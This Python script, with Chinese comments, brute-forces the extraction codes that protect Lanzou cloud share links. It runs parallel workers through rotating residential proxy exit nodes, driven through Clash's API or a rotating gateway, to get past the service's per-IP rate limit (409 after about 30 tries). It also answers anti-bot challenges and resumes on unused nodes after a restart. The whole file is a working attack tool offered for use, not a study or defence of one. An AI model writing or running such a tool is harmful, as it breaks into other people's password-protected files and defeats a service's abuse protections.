#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""lanzou_rot.py — 蓝奏云提取码爆破: Clash 住宅出口轮换 + 多出口并发

为什么:
  蓝奏判断接口 (ajaxfile.php) 按出口 IP 限流, 单 IP ~30 次就 409 "访问异常".
  一次 HTTP 往返 ~0.4s, 单线程只有 ~2.5 码/秒 —— 想再快只能多个 IP 同时打.
  做法: 并行 K 个 worker, 每个 worker 一个独立 Clash listener -> 独立代理组 ->
  独立出口节点; 节点池全局分配, 同一时刻不会有两个 worker 用同一个出口 IP.

用法:
  python3 lanzou_rot.py --url URL --preset digits --length 4 \
      --workers 4 --ports 7899,7900,7901,7902 \
      --groups 住宅入口,住宅入口-2,住宅入口-3,住宅入口-4
退出时自动把每个组的选中节点还原.
"""
import argparse
import json
import sys
import threading
import time
import urllib.parse

import requests

import lanzou_brute as lb
from clash_pipe import http as clash_http


def _select(group: str, node: str) -> None:
    st, txt = clash_http("PUT", "/proxies/" + urllib.parse.quote(group, safe=""), {"name": node})
    if "204" not in st:
        raise RuntimeError(f"切换 {group} -> {node[:40]} 失败: {st} {txt[:120]}")


class NodeAlloc:
    """全局节点下标: 每换一次节点领下一个, 各 worker 错开, 不会撞同一出口 IP.

    指针落盘: 重启后接着上一轮没打过的节点, 否则会一上来就撞到上次用完额度的
    节点, 白吃一波 409 (实测重启会连撞 50+ 个).
    """

    def __init__(self, n: int, ptr_path: str = ""):
        self.n = n
        self._lk = threading.Lock()
        self._i = 0
        self.ptr = ptr_path
        if ptr_path:
            try:
                self._i = int(open(ptr_path).read().strip() or 0)
            except Exception:
                pass

    def next(self) -> int:
        with self._lk:
            j = self._i % self.n
            self._i += 1
            if self.ptr:
                try:
                    open(self.ptr, "w").write(str(self._i))
                except Exception:
                    pass
            return j


class Stats:
    def __init__(self):
        self._lk = threading.Lock()
        self.tested = self.locked = self.rotations = self.errors = 0
        self.hit = None
        self.lock_streak = 0          # 连续 409 计数: 全池额度用尽时整体歇一会儿

    def add(self, tested=0, locked=0, rotations=0, errors=0):
        with self._lk:
            self.tested += tested
            self.locked += locked
            self.rotations += rotations
            self.errors += errors

    def snapshot(self):
        with self._lk:
            return self.tested, self.locked, self.rotations, self.errors


class Feed:
    """线程安全的候选分发."""

    def __init__(self, it):
        self.it = it
        self._lk = threading.Lock()

    def take(self):
        with self._lk:
            try:
                return next(self.it)
            except StopIteration:
                return None


class Exit:
    """一个 worker 专用的出口: 独享一个 Clash 组, 节点从全局池里领."""

    def __init__(self, group: str, alloc: NodeAlloc):
        _, t = clash_http("GET", "/proxies")
        d = json.loads(t)["proxies"]
        if group not in d:
            raise SystemExit(f"[!] Clash 里没有代理组 {group}")
        self.group = group
        self.nodes = list(d[group]["all"])
        if not self.nodes:
            raise SystemExit(f"[!] 代理组 {group} 是空的")
        self.alloc = alloc
        self.orig = d[group].get("now")
        self.cur = None

    def rotate(self) -> str:
        for _ in range(len(self.nodes)):
            name = self.nodes[self.alloc.next() % len(self.nodes)]
            try:
                _select(self.group, name)
            except Exception:
                continue
            self.cur = name
            return name
        raise RuntimeError(f"{self.group}: 所有节点都切换失败")

    def close(self):
        try:
            if self.orig:
                _select(self.group, self.orig)
        except Exception as exc:
            print(f"[!] 恢复 {self.group} 节点失败: {exc}")


class StaticExit:
    """不切 Clash 节点: 出口由旋转代理网关自己换."""

    def __init__(self, name: str):
        self.name = name
        self.cur = name

    def rotate(self) -> str:
        return self.name

    def close(self):
        pass


def ajax_session(px, referer):
    s = requests.Session()
    s.headers.update(lb.base_headers(referer, ajax=True))
    s.proxies = px
    return s


def one_worker(wid, args, port, group, feed, alloc, stop, stats):
    gw = getattr(args, "direct_proxy", "")
    if gw:
        proxy = gw
        exits = StaticExit(gw)
    else:
        proxy = f"http://127.0.0.1:{port}"
        exits = Exit(group, alloc)
    px = {"http": proxy, "https": proxy}

    def new_sess():
        # 旋转网关按连接换出口 IP: keep-alive 复用到节点额度用完, 换连接就是换 IP
        return ajax_session(px, args.url)

    def swap_sess():
        nonlocal sess
        if sess is not None:
            sess.close()
        sess = new_sess()

    try:
        ajax_url = fields = pwd_field = None
        born = 0.0
        sess = None
        used = 0
        cur = None
        cur_retries = 0

        while not stop.is_set():
            # ---- 需要 (重新) 取 sign ------------------------------------- #
            if ajax_url is None or (time.time() - born) > args.sign_ttl:
                got = False
                while not stop.is_set():
                    node = exits.rotate()
                    try:
                        s = lb.make_session(args.url, proxy, None, ua=lb.DESKTOP_UA)
                        r, _ = lb.fetch_through_shield(s, args.url, timeout=args.timeout)
                        a, f, p_, k = lb.parse_share_page(r.text, r.url)
                        s.close()
                        if not (a and f and f.get("sign")):
                            raise RuntimeError(f"页面里没有 sign (len={len(r.text)})")
                        ajax_url, fields, pwd_field, born = a, f, p_, time.time()
                        got = True
                        break
                    except Exception as exc:
                        print(f"\n[{wid}] 取 sign 失败 @ {str(node)[:36]}: {type(exc).__name__}")
                        if isinstance(exc, KeyboardInterrupt):
                            return
                if not got:
                    return
                swap_sess()
                used = 0

            # ---- 下一个码 ------------------------------------------------ #
            if cur is None:
                cur = feed.take()
                if cur is None:
                    return
                cur_retries = 0

            # ---- 节点额度用满就换 ---------------------------------------- #
            if used >= args.node_quota:
                exits.rotate()
                stats.add(rotations=1)
                swap_sess()
                used = 0

            data = dict(fields)
            data[pwd_field] = cur
            try:
                resp = sess.post(ajax_url, data=data, timeout=args.timeout, allow_redirects=False)
                verdict, detail = lb.evaluate(resp)
            except requests.RequestException as exc:
                verdict, detail = "error", type(exc).__name__

            if verdict == "hit":
                with stats._lk:
                    first = stats.hit is None
                    if first:
                        stats.hit = cur
                        if args.checkpoint:
                            lb._write_json(args.checkpoint, {"hit": cur, "detail": detail,
                                                             "url": args.url, "tested": stats.tested})
                if first:
                    print(f"\n[+] 命中! 提取码 = {cur}")
                    print(f"[+] 原始返回: {json.dumps(detail, ensure_ascii=False)[:400]}")
                stop.set()
                return

            if verdict == "miss":
                stats.add(tested=1)
                with stats._lk:
                    stats.lock_streak = 0
                used += 1
                cur = None
                continue

            if verdict == "stale":
                ajax_url = None
                continue

            if verdict == "challenge":
                lb.set_challenge_cookie(sess, resp.text, resp.url)
                cur_retries += 1
                if cur_retries > 3:
                    ajax_url = None
                continue

            # 409: 这个出口 IP 额度用完 -> 换节点, 当前码不丢
            if verdict == "lock":
                stats.add(locked=1)
                if args.verbose:
                    print(f"\n[{wid}] lock: {str(detail)[:100]}")
                with stats._lk:
                    stats.lock_streak += 1
                    streak = stats.lock_streak
                if streak >= 30:
                    # 整个池子都在 409: 额度窗口还没恢复, 歇 20s 再试
                    stop.wait(20)
                    with stats._lk:
                        stats.lock_streak = 0
                exits.rotate()
                stats.add(rotations=1)
                swap_sess()
                used = 0
                continue

            # error / unknown -> 换节点重试同一个码, 连续 6 次失败才放弃
            stats.add(errors=1)
            if args.verbose:
                print(f"\n[{wid}] {verdict}: {str(detail)[:150]}")
            cur_retries += 1
            if cur_retries > 6:
                cur = None            # 这个码放弃, 换下一个
                continue
            exits.rotate()
            stats.add(rotations=1)
            swap_sess()
            used = 0
    except Exception as exc:
        print(f"\n[{wid}] worker 退出: {type(exc).__name__}: {exc}")
    finally:
        if not args.no_restore:
            exits.close()


def main():
    p = lb.build_parser()
    p.add_argument("--groups", default="住宅入口", help="逗号分隔, 每个 worker 一个代理组")
    p.add_argument("--ports", default="", help="逗号分隔, 每个 worker 一个 listener 端口 (默认 7899 起)")
    p.add_argument("--via-listener", type=int, default=0, help="单 worker 时的端口简写")
    p.add_argument("--workers", type=int, default=1)
    p.add_argument("--node-quota", type=int, default=25,
                   help="每个节点最多测几个码 (单 IP 实测额度 ~30)")
    p.add_argument("--no-restore", action="store_true", help="退出时不恢复 Clash 节点")
    p.add_argument("--node-ptr", default="node_ptr", help="节点池下标指针文件, 空串=不落盘")
    p.add_argument("--direct-proxy", default="",
                   help="旋转代理网关 URL (如 http://user:pass@gw:port), 给了就不走 Clash 切节点")
    args = p.parse_args()
    if args.preset:
        args.charset = lb.PRESETS[args.preset]
    if not args.url:
        sys.exit("[!] 需要 --url")

    k = args.workers
    groups = [g.strip() for g in args.groups.split(",") if g.strip()]
    if args.ports:
        ports = [int(x) for x in args.ports.split(",") if x.strip()]
    elif args.via_listener:
        ports = [args.via_listener]
    else:
        ports = [7899 + i for i in range(k)]
    if args.direct_proxy:
        groups, ports = ["gw"] * k, [0] * k
        nodes0 = ["gw"]
        alloc = NodeAlloc(1, "")
    else:
        if len(groups) < k or len(ports) < k:
            sys.exit(f"[!] --workers {k} 需要至少 {k} 个组和 {k} 个端口 (groups={len(groups)} ports={len(ports)})")
        # 节点池大小以第一个组为准 (几个组的节点列表是同一份)
        _, t = clash_http("GET", "/proxies")
        d = json.loads(t)["proxies"]
        nodes0 = d.get(groups[0], {}).get("all") or []
        if not nodes0:
            sys.exit(f"[!] Clash 里没有组 {groups[0]} 或它是空的")
        alloc = NodeAlloc(len(nodes0), args.node_ptr)

    gen, total = lb.candidate_iter(args)
    for _ in range(args.start):
        next(gen, None)
    feed = Feed(gen)

    print(f"[*] {k} 个 worker, 节点池 {len(nodes0)} 个, 每节点 {args.node_quota} 码, "
          f"总候选 {total} (从第 {args.start} 个开始)")
    for i in range(k):
        if args.direct_proxy:
            print(f"    w{i + 1}: {args.direct_proxy} (旋转网关)")
        else:
            print(f"    w{i + 1}: :{ports[i]} -> {groups[i]}")

    stats = Stats()
    stop = threading.Event()
    t0 = time.time()
    ths = []
    for i in range(k):
        th = threading.Thread(target=one_worker, daemon=True,
                              args=(i + 1, args, ports[i], groups[i], feed, alloc, stop, stats))
        th.start()
        ths.append(th)

    last = 0.0
    try:
        while any(t.is_alive() for t in ths):
            time.sleep(0.5)
            now = time.time()
            if now - last >= 1.0:
                last = now
                tested, locked, rots, errs = stats.snapshot()
                sys.stdout.write(f"\r[*] 已测 {tested:<6} {tested / max(now - t0, 1e-6):5.2f}/s  "
                                 f"换节点 {rots:<4} 409 {locked:<4} 异常 {errs:<4}")
                sys.stdout.flush()
            if stats.hit:
                stop.set()
        for th in ths:
            th.join(timeout=1)
    except KeyboardInterrupt:
        stop.set()
        for th in ths:
            th.join(timeout=3)
        print(f"\n[!] 中断, 已测 {stats.tested} 个")
        return 130

    tested, locked, rots, errs = stats.snapshot()
    if stats.hit:
        print(f"\n[+] 完成: 提取码 {stats.hit}, 共测 {tested} 个, 耗时 {time.time() - t0:.0f}s")
        return 0
    print(f"\n[-] 候选跑完, 共 {tested} 个未命中, 换节点 {rots} 次, 409 {locked} 次, "
          f"异常 {errs} 次, 耗时 {time.time() - t0:.0f}s")
    return 1


def _selftest():
    # 节点池分配: 两个线程永不重复拿到同一个下标
    a = NodeAlloc(7)
    got = [a.next() for _ in range(14)]
    assert got == [0, 1, 2, 3, 4, 5, 6, 0, 1, 2, 3, 4, 5, 6], got
    # 指针落盘: 重启后接着用
    import os
    import tempfile
    tf = os.path.join(tempfile.gettempdir(), "lanzou_node_ptr_test")
    try:
        os.remove(tf)
    except OSError:
        pass
    b = NodeAlloc(5, tf)
    assert b.next() == 0 and b.next() == 1
    c = NodeAlloc(5, tf)
    assert c.next() == 2, c._i
    os.remove(tf)
    f = Feed(iter(["a", "b"]))
    assert f.take() == "a" and f.take() == "b" and f.take() is None
    st = Stats()
    st.add(tested=1, errors=2)
    st.add(locked=0)
    assert st.snapshot() == (1, 0, 0, 2), st.snapshot()
    se = StaticExit("http://gw:1")
    assert se.rotate() == "http://gw:1"
    se.close()
    print("selftest ok")


if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--selftest":
        _selftest()
    else:
        sys.exit(main())
